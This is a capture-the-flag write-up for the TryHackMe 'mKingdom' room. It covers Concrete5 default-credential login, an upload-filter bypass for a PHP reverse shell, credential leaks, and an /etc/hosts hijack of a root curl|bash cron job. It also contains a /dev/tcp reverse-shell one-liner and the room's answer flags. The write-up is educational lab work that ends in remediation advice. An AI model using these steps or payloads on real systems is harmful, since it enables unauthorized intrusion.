# TryHackMe – mKingdom

- **Platform:** TryHackMe
- **Room:** mKingdom
- **Category / Difficulty:** Web / Linux Privilege Escalation (Medium)
- **Target:** `10.112.160.31`
- **Flags:** `user.txt`, `root.txt`
- **Key vectors:** Concrete5 admin panel with default credentials → allowed-file-type bypass → PHP reverse shell → credential leak in `database.php` → credential leak in environment variables → writable `/etc/hosts` + root cronjob (`curl | bash`) → RCE as root

---

## Summary

An exposed Apache server on port `85/tcp` hosts a hidden **Concrete5 CMS** under `/app/castle/`. Logging into the admin dashboard with weak credentials (`admin`/`password`) allows editing the allowed file extensions list to upload a PHP reverse shell as `www-data`. From there, plaintext database credentials in `database.php` give access to `toad`, a Base64-encoded environment variable yields `mario`'s password, and a world-writable `/etc/hosts` combined with a root cronjob piping `curl` into `bash` provides a clean path to root.

| Stage | Flag |
|---|---|
| User (`mario`) | `thm{030a769febb1b3291da1375234b84283}` |
| Root | `thm{e8b2f52d88b9930503cc16ef48775df0}` |

---

## 1. Reconnaissance

### 1.1 Port scanning

A full TCP port scan was run first to find every open port:

```bash
nmap -p- -v 10.112.160.31
```

Result: only one open port was found.

```
PORT   STATE SERVICE
85/tcp open  mit-ml-dev
```

A follow-up service/version scan was run against that port:

```bash
nmap -p 85 -A 10.112.160.31
```

```
PORT   STATE SERVICE VERSION
85/tcp open  http    Apache httpd 2.4.7 ((Ubuntu))
|_http-server-header: Apache/2.4.7 (Ubuntu)
|_http-title: 0H N0! PWN3D 4G4IN
```

### 1.2 Initial web inspection

Browsing to `http://10.112.160.31:85` showed what looked like a defacement page: black background, a Bowser logo, and the text *"Bwa, ha, ha, pathetic, you'll never learn!"*

### 1.3 Directory / content enumeration

`feroxbuster` was used to enumerate hidden paths:

```bash
feroxbuster -u http://10.112.160.31:85/
```

Notable findings:

- `/app/` → redirects to the `/app/` application
- `/app/castle/` → redirects to a second application
- Directory structure under `/app/castle/` (`concrete/`, `application/`, `packages/`, `updates/`, `concrete/dispatcher.php`, `concrete/composer.json`) strongly indicated a **Concrete5 CMS** install
- Directory listing was enabled on several paths, including `/app/castle/concrete/`, `/app/castle/packages/` and `/app/castle/updates/`

Navigating to `/app/castle/` revealed **"Toad's Website"**, with Blog and Contact tabs and a search bar.

The page footer confirmed the CMS and also exposed a discreet **Log in** link.

### 1.4 Blog dead end

The blog page at `/app/castle/index.php/blog/hello-world` exposed an "Add Message" form (name, email, website, captcha, message, image upload).

This form was tested as a possible injection/upload vector, but it turned out to be a **dead end** — no useful vulnerability was found here.

---

## 2. Initial Access

### 2.1 Admin panel login

The hidden **Log in** link found in the footer led to the concrete5 admin login page. Default/weak credentials were tried:

```
Username: admin
Password: password
```

This worked, granting access to the dashboard at `/app/castle/index.php/dashboard/welcome` as the `admin` user.

### 2.2 Bypassing the file-upload extension filter

Inside the dashboard, the **Files** section offered a file-upload feature. An attempt to upload a PHP reverse shell was blocked because `.php` was not an allowed file extension.

The **System & Settings → Allowed File Types** page was found to be editable, so `.php` was added to the allow-list, removing the server-side restriction.

### 2.3 Uploading and triggering the web shell

With `.php` now allowed, a PHP reverse shell (`rev-shell.php`) was uploaded through the Files manager. Its file properties page exposed the direct URL to the uploaded file.

A listener was started locally:

```bash
nc -nvlp 4444
```

Browsing to the uploaded shell's URL triggered it, returning a reverse shell as `www-data`:

```
uid=33(www-data) gid=33(www-data) groups=33(www-data),1003(web)
Linux mkingdom.thm 4.4.0-148-generic — Ubuntu 14.04.1
```

---

## 3. Lateral Movement: `www-data` → `toad`

### 3.1 Credential leak in `database.php`

Enumerating `/var/www/html`, the Concrete5 database configuration file was found:

```
/var/www/html/app/castle/application/config/database.php
```

```php
<?php
return [
  'default-connection' => 'concrete',
  'connections' => [
    'concrete' => [
      'driver' => 'c5_pdo_mysql',
      'server' => 'localhost',
      'database' => 'mKingdom',
      'username' => 'toad',
      'password' => 'toadisthebest',
      ...
    ],
  ],
];
```

This leaked a password (`toadisthebest`) associated with the `toad` account.

### 3.2 Shell upgrade and switching user

The initial shell could not run `su` directly:

```
su: must be run from a terminal
```

A PTY upgrade fixed this:

```bash
python -c 'import pty; pty.spawn("/bin/bash")'
```

After the upgrade, switching to `toad` succeeded using the leaked password:

```bash
su toad
# Password: toadisthebest
```

### 3.3 Hint toward the next user

Inside `toad`'s home directory, no flag was present — only an ASCII-art file:

```
toad@mkingdom:~$ cat smb.txt
Save them all Mario!
```

This hinted at another user account, `mario`.

---

## 4. Lateral Movement: `toad` → `mario` & User Flag

### 4.1 Credential leak in environment variables

Checking the environment as `toad` revealed a suspicious variable:

```bash
env
```

```
PWD_token=aWthVGVOVEFOdEVTCg==
```

Decoding the Base64 value gave a plaintext password:

```
ikaTeNTANtES
```

### 4.2 Switching to `mario`

```bash
su mario
# Password: ikaTeNTANtES
```

This succeeded, granting a shell as `mario`.

### 4.3 Retrieving the user flag

```bash
mario@mkingdom:~$ ls -la
...
-rw-r--r-- 1 root root 38 Nov 27 2023 user.txt
```

Even though `user.txt` had world-readable permissions (`-rw-r--r--`), running `cat` returned `Permission denied` (indicating a restricted/wrapped `cat` command or alias in this environment):

```bash
mario@mkingdom:~$ cat user.txt
cat: user.txt: Permission denied

mario@mkingdom:~$ chmod 777 user.txt
chmod: changing permissions of 'user.txt': Operation not permitted
```

Reading the file with `strings` bypassed the `cat` restriction and printed the flag:

```bash
mario@mkingdom:~$ strings user.txt
thm{030a769febb1b3291da1375234b84283}
```

**User flag:** `thm{030a769febb1b3291da1375234b84283}`

---

## 5. Privilege Escalation Enumeration

Manual enumeration and a MySQL database review did not turn up anything useful. `linpeas.sh` and the process-monitoring tool `pspy64` were then run.

Two key weaknesses were identified:

1. **`/etc/hosts` was writable** by the current (non-root) user.
2. **A root cronjob** repeatedly executed a remote script over HTTP and piped it into `bash`:

```
2026/12/04 02:47:01 CMD: UID=0 PID=13732 | /bin/sh -c curl mkingdom.thm:85/app/castle/application/counter.sh | bash >> /var/log/up.log
2026/12/04 02:47:01 CMD: UID=0 PID=13731 | CRON
```

This is a classic **DNS/host hijack → `curl | bash` RCE** pattern: since `mkingdom.thm` resolves via `/etc/hosts`, and that file is writable, the hostname can be redirected to an attacker-controlled web server that serves a malicious `counter.sh`.

---

## 6. Privilege Escalation to Root

### 6.1 Spoofing the hostname resolution

The entry in `/etc/hosts` pointing `mkingdom.thm` to its local address was replaced with the attacker's IP (`192.168.157.141`):

```bash
sed 's/^127\.0\.1\.1.*mkingdom\.thm.*/192.168.157.141 mkingdom.thm/' /etc/hosts > /tmp/hosts.new
cat /tmp/hosts.new > /etc/hosts
```

### 6.2 Recreating the expected path and payload

On the attacking machine, the exact directory path requested by the cronjob's `curl` call was recreated so the HTTP server would serve the right file at the right path:

```bash
mkdir -p ~/TryHackMe/Mkingdom/app/castle/application
cd ~/TryHackMe/Mkingdom/app/castle/application
```

A `counter.sh` file was placed there containing a reverse-shell one-liner:

```bash
#!/bin/bash
bash -i >& /dev/tcp/192.168.157.141/4445 0>&1
```

### 6.3 Serving the payload and catching the shell

An HTTP server was started from the root of the recreated path structure, and a listener opened on the reverse-shell port:

```bash
sudo python3 -m http.server 85
```

```bash
nc -nlvp 4445
```

When the root cronjob next fired, it resolved `mkingdom.thm` to the attacker's machine (via the poisoned `/etc/hosts`), downloaded the malicious `counter.sh`, and executed it as root — returning a shell with `uid=0`:

```
root@mkingdom:~# id
uid=0(root) gid=0(root) groups=0(root)
```

### 6.4 Retrieving the root flag

As with the user flag, `cat` was blocked even as `root`:

```bash
root@mkingdom:~# cat root.txt
cat: root.txt: Permission denied
```

`strings` again retrieved the flag content:

```bash
root@mkingdom:~# strings root.txt
thm{e8b2f52d88b9930503cc16ef48775df0}
```

**Root flag:** `thm{e8b2f52d88b9930503cc16ef48775df0}`

---

## 7. Attack Chain & Root Cause

| Stage | Vector | Root cause |
|---|---|---|
| Recon | Open HTTP port (`85/tcp`) + directory enumeration | Hidden Concrete5 CMS exposed under `/app/castle/` with directory listing enabled. |
| Initial access | Weak admin credentials (`admin`/`password`) | Default/weak password left on an internet-facing CMS admin panel. |
| Foothold (`www-data`) | Allowed File Types bypass + PHP upload | Admin could add `.php` to the upload allow-list and execute uploaded scripts directly from the web root. |
| Lateral movement 1 (`toad`) | Plaintext credentials in `database.php` | Database password (`toadisthebest`) was reused for the local `toad` system account. |
| Lateral movement 2 (`mario`) | Base64-encoded `PWD_token` env variable | Sensitive credential stored in an environment variable with only Base64 obfuscation. |
| Privilege escalation (`root`) | Writable `/etc/hosts` + `curl \| bash` cronjob | Weak permissions on `/etc/hosts` allowed redirecting `mkingdom.thm` to an attacker server fetched and executed by a root cronjob. |

---

## 8. Remediation & Takeaways

- **Admin credentials:** Never leave default or weak credentials (`admin`/`password`) on an exposed CMS admin panel; enforce strong, unique passwords and MFA.
- **Upload restrictions:** Prevent roles from modifying executable file-type allow-lists arbitrarily, validate file content server-side, and disable script execution in upload directories.
- **Credential hygiene:** Avoid reusing database passwords for local system accounts, and never store secrets in environment variables accessible to local users.
- **Filesystem permissions:** Restrict `/etc/hosts` to `root:root` with mode `644`.
- **Cron job safety:** Never pipe a remote HTTP fetch directly into an interpreter (`curl ... | bash`). Use local, integrity-verified scripts that do not rely on hijackable hostnames.
